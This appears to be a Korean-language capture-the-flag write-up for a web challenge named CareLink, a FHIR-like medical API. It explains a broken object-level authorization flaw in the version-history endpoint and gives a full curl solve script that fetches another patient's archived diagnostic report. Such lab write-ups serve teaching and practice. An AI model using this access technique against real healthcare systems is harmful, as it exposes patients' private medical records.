# CareLink

- 분야: Web
- 점수: 209
- 플래그: `LISATHON{healthcare_86b0855b38742b40c2653b35}`
- 풀이 시각: 2026-12-12 09:32~09:33 KST 무렵, 약 3분
- 원본 기록: `web/carelink/notes.md`, `web/carelink/report.md`

## 문제 요약

`https://carelink.ctf.schlisa.org`의 FHIR 비슷한 의료 API. 데모 계정 `alex.demo`가 주어진다. 다른 환자의 DiagnosticReport 이전 버전(보관본)에 QA 카나리가 남아 있다. API 문서 사본은 `docs_zip/carelink/api-reference.md`.

## 핵심 원리

BOLA/IDOR(OWASP API1).

- 현재 버전 조회 `/fhir/DiagnosticReport/{id}`는 환자 소유권을 검사하지만, 같은 자원의 버전 조회 `/fhir/DiagnosticReport/{id}/_history/{version}`은 검사하지 않는다. 데이터가 같아도 경로가 다르면 검사도 따로 있어야 하는데 빠져 있었다.
- 대상 id는 추측할 필요가 없었다. 내 보고서의 확장 필드(extension)에 있는 처리 배치 번호로 배치 manifest를 조회하면 같은 배치에 속한 다른 환자의 보고서 id와 보관 경로가 그대로 나온다.

## 풀이 과정

1. `POST /api/login`(alex.demo) → `/api/me`로 Patient/pt-1001 확인(`cap/01_login.txt`, `cap/02_me.txt`).
2. `GET /fhir/DiagnosticReport?patient=pt-1001` → dr-1001, extension `urn:carelink:processing-batch` = `BATCH-26-071`(`cap/03_reports.txt`).
3. `GET /api/lab/batches/BATCH-26-071/manifest` → 같은 배치의 dr-2048 v1, v2 보관 경로가 함께 나옴(`cap/04_manifest.txt`).
4. `GET /fhir/DiagnosticReport/dr-2048` → 403 "does not belong to your patient account"(`cap/05_current.txt`).
5. `GET /fhir/DiagnosticReport/dr-2048/_history/1` → 200. subject는 Patient/pt-2048이고 conclusion에 카나리(플래그)가 있다(`cap/06_hist1.txt`).
6. `_history/2`는 status amended로 카나리가 지워진 판이었다(`cap/07_hist2.txt`).

## 재현 명령

`solve.sh` 전체:

```bash
#!/usr/bin/env bash
set -e
B=https://carelink.ctf.schlisa.org
J=$(mktemp)
curl -s -c "$J" -H 'Content-Type: application/json' --data '{"username":"alex.demo","password":"PatientDemo!2026"}' $B/api/login >/dev/null
curl -s -b "$J" "$B/fhir/DiagnosticReport?patient=pt-1001" | grep -o 'BATCH-[0-9-]*'; sleep 1
curl -s -b "$J" $B/api/lab/batches/BATCH-26-071/manifest; echo; sleep 1
curl -s -b "$J" $B/fhir/DiagnosticReport/dr-2048/_history/1 | grep -o 'LISATHON{[^}]*}'
rm -f "$J"
```

```bash
bash solve.sh
```

## 검증

- 플래그는 `cap/06_hist1.txt`에서 grep으로 추출했다. 데이터에서 다른 LISATHON 후보나 미끼 문구는 없었다.
- `solve.sh`를 1회 다시 실행해 같은 값을 재현했다.

## 전체 스크립트

- `web/carelink/solve.sh`
- 원본 응답: `web/carelink/cap/01~07`
